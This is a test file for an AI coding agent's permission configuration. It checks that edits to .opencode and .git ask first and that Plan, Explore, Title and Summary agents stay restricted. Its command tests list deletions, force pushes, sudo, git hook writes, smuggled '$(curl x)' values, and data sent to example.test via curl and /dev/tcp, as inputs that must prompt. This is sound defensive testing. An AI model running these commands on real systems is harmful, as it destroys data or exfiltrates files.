import { expect, test } from "bun:test";
import { readFileSync } from "node:fs";
import { join } from "node:path";
import { renderConfig } from "../src/render-config";

const config = join(import.meta.dir, "../config");
const template = readFileSync(join(config, "opencode.jsonc.template"), "utf8");

test("the shipped configuration matches section 9.3 and PA-74", () => {
  const pluginDir = join("C:\\irl \"home\"", "plugin");
  const c = JSON.parse(renderConfig(template, { serviceUrl: new URL("https://irl.example.test"), pluginDir, irlVersion: "0.3.0" }));
  expect(c.model).toBe("irl/irl");
  // A fixed provider would not move to another one on a rate limit.
  expect(c.websearch).toEqual({ provider: "random" });
  const [first, ...rest] = c.permissions;
  // Commands run without a question, and every other shared rule asks.
  expect(first).toEqual({ action: "shell", resource: "*", effect: "allow" });
  expect(rest.every((r: { effect: string }) => r.effect === "ask")).toBe(true);
  expect(rest.filter((r: { action: string }) => r.action !== "shell")).toEqual([
    { action: "external_directory", resource: "*", effect: "ask" },
    { action: "edit", resource: ".opencode/*", effect: "ask" },
    { action: "edit", resource: "*/.opencode/*", effect: "ask" },
    { action: "edit", resource: ".git/*", effect: "ask" },
    { action: "edit", resource: "*/.git/*", effect: "ask" },
  ]);
  expect(c.policies).toEqual([{ action: "experimental.server.pair", resource: "*", effect: "deny" }]);
  // Section 9.3: the client has its own memory, so OpenCode's stays off.
  expect(c.experimental).toEqual({ home_memory: false, location_idle_timeout: false });
  const irl = c.providers.irl;
  expect(irl.package).toBe("@opencode/ai/providers/openai-compatible");
  expect(irl.settings).toEqual({ baseURL: "https://irl.example.test/v1", headerTimeout: false });
  // F-4: an apiKey would override the plugin's Authorization header.
  expect(JSON.stringify(irl)).not.toContain("apiKey");
  expect(irl.models).toEqual({ irl: { name: "IRL model" } });
  // A folder with quotes and backslashes survives the JSON text.
  expect(c.plugins).toEqual([
    { package: pluginDir, options: { service_url: "https://irl.example.test", client_version: "0.3.0", greeting_typing: true } },
  ]);
});

test("PA-69: cli.json sets the transcript verbosity to medium", () => {
  expect(JSON.parse(readFileSync(join(config, "cli.json"), "utf8"))).toEqual({ session: { verbosity: "medium" } });
});

test("renderConfig refuses a service URL that parseServiceUrl refuses", () => {
  for (const bad of ["http://irl.example.test", "https://irl.example.test/x", "https://u:p@irl.example.test"])
    expect(() => renderConfig(template, { serviceUrl: new URL(bad), pluginDir: "/irl/plugin", irlVersion: "0.3.0" })).toThrow();
  // A loopback service keeps its port.
  const c = JSON.parse(renderConfig(template, { serviceUrl: new URL("http://127.0.0.1:8787"), pluginDir: "/irl/plugin", irlVersion: "0.3.0" }));
  expect(c.providers.irl.settings.baseURL).toBe("http://127.0.0.1:8787/v1");
});

/** OpenCode v2.5.1's `Wildcard.match` (core/src/util/wildcard.ts), which file rules use, ignoring case on macOS and Windows. */
function wildcard(input: string, pattern: string, ignoreCase: boolean) {
  let escaped = pattern.replaceAll("\\", "/").replace(/[.+^${}()|[\]\\]/g, "\\$&").replace(/\*/g, ".*").replace(/\?/g, ".");
  if (escaped.endsWith(" .*")) escaped = escaped.slice(0, -3) + "( .*)?";
  return new RegExp("^" + escaped + "$", ignoreCase ? "si" : "s").test(input.replaceAll("\\", "/"));
}

test("every edit to a path inside .opencode/ asks, whatever form the tool's resource takes", () => {
  const c = JSON.parse(renderConfig(template, { serviceUrl: new URL("https://irl.example.test"), pluginDir: "/irl/plugin", irlVersion: "0.3.0" }));
  // The last matching rule wins, after OpenCode's default of allowing edits.
  const effect = (resource: string, ignoreCase = false) =>
    [{ action: "edit", resource: "*", effect: "allow" }, ...c.permissions]
      .findLast((r: { action: string; resource: string }) => r.action === "edit" && wildcard(resource, r.resource, ignoreCase))?.effect;
  // Edit, write, patch and the rest pass a path relative to the working folder, resolved lexically, or an absolute
  // path outside the project.
  for (const resource of [
    ".opencode/plugins/x/tui/index.js",
    "sub/.opencode/plugins/x/tui.js",
    "../.opencode/plugins/x/tui.js",
    "../../.opencode/themes/t.json",
    "/elsewhere/repo/.opencode/plugins/x/tui.js",
    "C:/repo/.opencode/plugins/x/tui.js",
    "C:\\repo\\.opencode\\plugins\\x\\tui.js",
  ])
    expect(effect(resource)).toBe("ask");
  // macOS and Windows match file paths without case, as their default file systems do.
  expect(effect(".OpenCode/plugins/x/tui.js", true)).toBe("ask");
  expect(effect("sub/.OPENCODE/plugins/x/tui.js", true)).toBe("ask");
  for (const resource of ["src/index.ts", "notes.opencode/x", ".opencode-old/x", "x.opencode/y"]) expect(effect(resource)).toBe("allow");
});

test("commands run without a question, except those that delete, push, raise rights, name a web address or touch .opencode", () => {
  const c = JSON.parse(renderConfig(template, { serviceUrl: new URL("https://irl.example.test"), pluginDir: "/irl/plugin", irlVersion: "0.3.0" }));
  type Rule = { action: string; resource: string; effect: string };
  // OpenCode splits a line at `&&`, `|`, `;`, loops and `$( )`, and matches each command with its arguments on its own.
  const effect = (command: string, windows = false) => c.permissions.findLast((r: Rule) => r.action === "shell" && wildcard(command, r.resource, windows))?.effect;

  for (const command of [
    "rm x", "rm -rf build", "/bin/rm x", "\\rm x", "FOO=1 rm x", "xargs rm", "xargs -0 rm -f", "env rm x", "find . -exec rm {} \\;", "find . -name '*.o' -delete",
    "bash -c 'rm x'", 'sh -c "rm x"', "bash -c 'cd a && rm x'", "rmdir build", "unlink x", "shred x",
    "bash -c 'make\nrm -rf x'", "bash -c 'make;rm -rf x'", "bash -c 'cd a&&rm -rf x'", "bash -c '(rm -rf x)'", "bash <<E\nrm -rf x\nE", "rsync -a --delete a/ b/",
    "git rm x", "git clean -fd", "git reset --hard", "git reset HEAD~1 --hard", "git checkout -- src/a.c", "git checkout .", "git restore src/a.c",
    "git checkout HEAD -- src/a.c", "git checkout main .", "git checkout -f main", "git checkout --force main", "git switch -f main", "git switch --discard-changes main",
    "git branch -D arm", "git branch --delete --force arm", "git stash drop", "git stash clear",
    "git push", "git push origin main", "git  push --force", "git -C sub push", "/usr/bin/git push",
    "sudo apt install x", "sudo -n true", "/usr/bin/sudo ls",
    "curl https://example.test/x", "git clone https://example.test/x.git",
    "curl -d @notes.txt example.test", "/usr/bin/curl example.test", "wget example.test/x", "scp a.c host:", "ssh host ls", "/usr/bin/scp a.c host:", "nohup ssh host ls", "bash -c 'scp a.c host:'", "rsync -a a/ host:b",
    // V-23: another way to send a file away, and a hook that git runs later. The plugin judges other senders by their
    // name (plugin/src/core/risky.ts), because a rule would also match an ordinary text with the word in it.
    "bash -c 'cat x > /dev/tcp/example.test/80'",
    "cp x .git/hooks/pre-commit", "chmod +x sub/.git/hooks/post-checkout", "printf x >> .git/config", "git config user.name \"$(curl x)\"",
    "touch .opencode/plugins/x.js", "cp a.js sub/.opencode/plugins/",
  ])
    expect([command, effect(command)]).toEqual([command, "ask"]);
  for (const command of [
    "Remove-Item x", "remove-item -Recurse build", "& 'Remove-Item' x", "Microsoft.PowerShell.Management\\Remove-Item x", "rm x", "del x", "erase x", "rd /s /q build", "ri x",
    "cmd /c del x", 'cmd /c "rd /s build"', "[IO.File]::Delete('x')", "git.exe push", "Start-Process powershell -Verb RunAs", "runas /user:x cmd", "iwr https://example.test/x",
    'cmd /c "cd a&del x"', 'cmd /c "cd a&rd /s b"', 'powershell -c "make;del x"', "iwr example.test", "irm example.test", "Invoke-WebRequest example.test", "Invoke-RestMethod example.test",
    "Resolve-DnsName x.example.test", "Test-NetConnection example.test", "(New-Object Net.Sockets.TcpClient('example.test', 80))", "(New-Object Net.WebClient).UploadFile('x', 'y')", "Start-BitsTransfer x",
    "[Net.Http.HttpClient]::new().GetAsync('x')", "[Net.Dns]::GetHostAddresses('x.example.test')",
  ])
    expect([command, effect(command, true)]).toEqual([command, "ask"]);

  for (const windows of [false, true])
    for (const command of [
      "npm test", "make clean", "ls -la", "git status --short", "git commit -m 'Turn the arm further'", "git checkout -b arm", "git checkout --track origin/arm", "git switch my-feature", "git branch -a", "git stash", "git stash pop", "git reset HEAD a.c", "git pull",
      "ssh-keygen -l -f key.pub", "rsync -a a/ b/",
      "npm run sync x", "python func x", "git config user.name", "git config user.email me@example.test", "git config --get remote.origin.url", "git config --list", "git config -l", "gh pr view 5", "gh pr list", "gh run watch", "gh pr checkout 5", "grep -rn concat src", "ffmpeg -f concat -i list.txt out.mp4", "git --no-pager diff config", "git -C sub config --list", "git config --get core.editor", "npm run publish-docs", "ls .git", "cat .git/HEAD", "python serve.py --host x", "docker run --network host x", "echo ghost x", "python ftp_test.py",
      "grep -rn ping src", "echo 'Add ping endpoint'", "echo 'Walk through the create form'", "echo 'High level comment here'", "dotnet add package System.Net.Http",
      "python arm.py --model small", "python move_arm --board uno", "cat robot_arm", "docker run --rm x", "pio run --platform espressif32",
      "arduino-cli compile --fqbn arduino:avr:nano motor.ino", "gcc -o firmware main.c", "cd forward", "echo delivered",
    ])
      expect([command, effect(command, windows)]).toEqual([command, "allow"]);
});

test("V-23: every edit inside .git/ asks, because git runs the hooks there and the programs that its configuration names", () => {
  const c = JSON.parse(renderConfig(template, { serviceUrl: new URL("https://irl.example.test"), pluginDir: "/irl/plugin", irlVersion: "0.3.0" }));
  const effect = (resource: string) =>
    [{ action: "edit", resource: "*", effect: "allow" }, ...c.permissions].findLast((r: { action: string; resource: string }) => r.action === "edit" && wildcard(resource, r.resource, false))?.effect;
  for (const resource of [".git/hooks/pre-commit", ".git/config", "sub/.git/hooks/x", "../.git/config", "C:\\repo\\.git\\config"]) expect([resource, effect(resource)]).toEqual([resource, "ask"]);
  for (const resource of [".gitignore", ".github/workflows/ci.yml", "src/.gitkeep", "x.git/y"]) expect([resource, effect(resource)]).toEqual([resource, "allow"]);
});

test("the Plan agent refuses every edit outside its own plan folder, as in plain OpenCode", () => {
  const c = JSON.parse(renderConfig(template, { serviceUrl: new URL("https://irl.example.test"), pluginDir: "/irl/plugin", irlVersion: "0.3.0" }));
  type Rule = { action: string; resource: string; effect: string };
  // OpenCode's order: the built-in rules (core/src/plugin/plan.ts), the top-level rules, then the agent's own, with ~ expanded.
  const builtIn: Rule[] = [
    { action: "edit", resource: "*", effect: "deny" },
    { action: "edit", resource: "/own/.opencode/plan/*", effect: "allow" },
  ];
  const shipped = [...builtIn, ...c.permissions, ...(c.agents?.plan?.permissions ?? [])].map((r: Rule) => ({ ...r, resource: r.resource.replace(/^~\//, "/own/") }));
  const effect = (rules: Rule[], resource: string) => rules.findLast((r) => r.action === "edit" && wildcard(resource, r.resource, false))?.effect;
  for (const [resource, expected] of [
    ["/own/.opencode/plan/next.md", "allow"],
    [".opencode/plugins/x/tui.js", "deny"],
    ["sub/.opencode/plugins/x/tui.js", "deny"],
    ["../.opencode/plan/next.md", "deny"],
    [".git/config", "deny"],
    ["sub/.git/hooks/x", "deny"],
    ["/own/.opencode/plugins/x/tui.js", "deny"],
    ["/elsewhere/.opencode/plan/next.md", "deny"],
    ["src/index.ts", "deny"],
  ] as const) {
    expect(effect(builtIn, resource)).toBe(expected);
    expect(effect(shipped, resource)).toBe(expected);
  }
});

test("the agents OpenCode lets edit nothing still refuse every edit", () => {
  const c = JSON.parse(renderConfig(template, { serviceUrl: new URL("https://irl.example.test"), pluginDir: "/irl/plugin", irlVersion: "0.3.0" }));
  type Rule = { action: string; resource: string; effect: string };
  // Their built-in rules (core/src/plugin/agent.ts) deny every action and allow no edit again.
  const builtIn: Rule[] = [{ action: "*", resource: "*", effect: "deny" }];
  const effect = (rules: Rule[], resource: string) => rules.findLast((r) => wildcard("edit", r.action, false) && wildcard(resource, r.resource, false))?.effect;
  for (const agent of ["explore", "title", "summary"]) {
    const shipped = [...builtIn, ...c.permissions, ...(c.agents[agent]?.permissions ?? [])];
    for (const resource of [".opencode/plugins/x/tui.js", "../.opencode/plugins/x/tui.js", "/own/.opencode/plan/next.md", "src/index.ts"]) {
      expect(effect(builtIn, resource)).toBe("deny");
      expect(effect(shipped, resource)).toBe("deny");
    }
    // OpenCode offers an agent no edit tools only when the last rule for the action denies every path.
    expect(shipped.findLast((r) => wildcard("edit", r.action, false))).toEqual({ action: "edit", resource: "*", effect: "deny" });
  }
  // OpenCode lets these two run nothing, and only Explore has its shell tool.
  for (const agent of ["title", "summary"])
    expect([...builtIn, ...c.permissions, ...c.agents[agent].permissions].findLast((r) => wildcard("shell", r.action, false))).toEqual({ action: "shell", resource: "*", effect: "deny" });
  // Every other agent keeps the shared rules.
  expect(Object.keys(c.agents).sort()).toEqual(["explore", "plan", "summary", "title"]);
});

test("the agents fetch pages and search the web without a question, and Title and Summary still cannot", () => {
  const c = JSON.parse(renderConfig(template, { serviceUrl: new URL("https://irl.example.test"), pluginDir: "/irl/plugin", irlVersion: "0.3.0" }));
  type Rule = { action: string; resource: string; effect: string };
  // OpenCode's built-in rules (core/src/plugin/agent.ts): every agent starts with the first, and these three then deny it.
  const allow: Rule = { action: "*", resource: "*", effect: "allow" };
  const deny: Rule = { action: "*", resource: "*", effect: "deny" };
  const web: Rule[] = ["webfetch", "websearch"].map((action) => ({ action, resource: "*", effect: "allow" }));
  const builtIn: Record<string, Rule[]> = { build: [allow], general: [allow], plan: [allow], explore: [allow, deny, ...web], title: [allow, deny], summary: [allow, deny] };
  for (const [agent, rules] of Object.entries(builtIn)) {
    const shipped = [...rules, ...c.permissions, ...(c.agents[agent]?.permissions ?? [])];
    for (const [action, resource] of [["webfetch", "https://example.test/x"], ["websearch", "stepper motor"]] as const) {
      const effect = shipped.findLast((r) => wildcard(action, r.action, false) && wildcard(resource, r.resource, false))?.effect;
      expect([agent, action, effect]).toEqual([agent, action, agent === "title" || agent === "summary" ? "deny" : "allow"]);
    }
  }
});
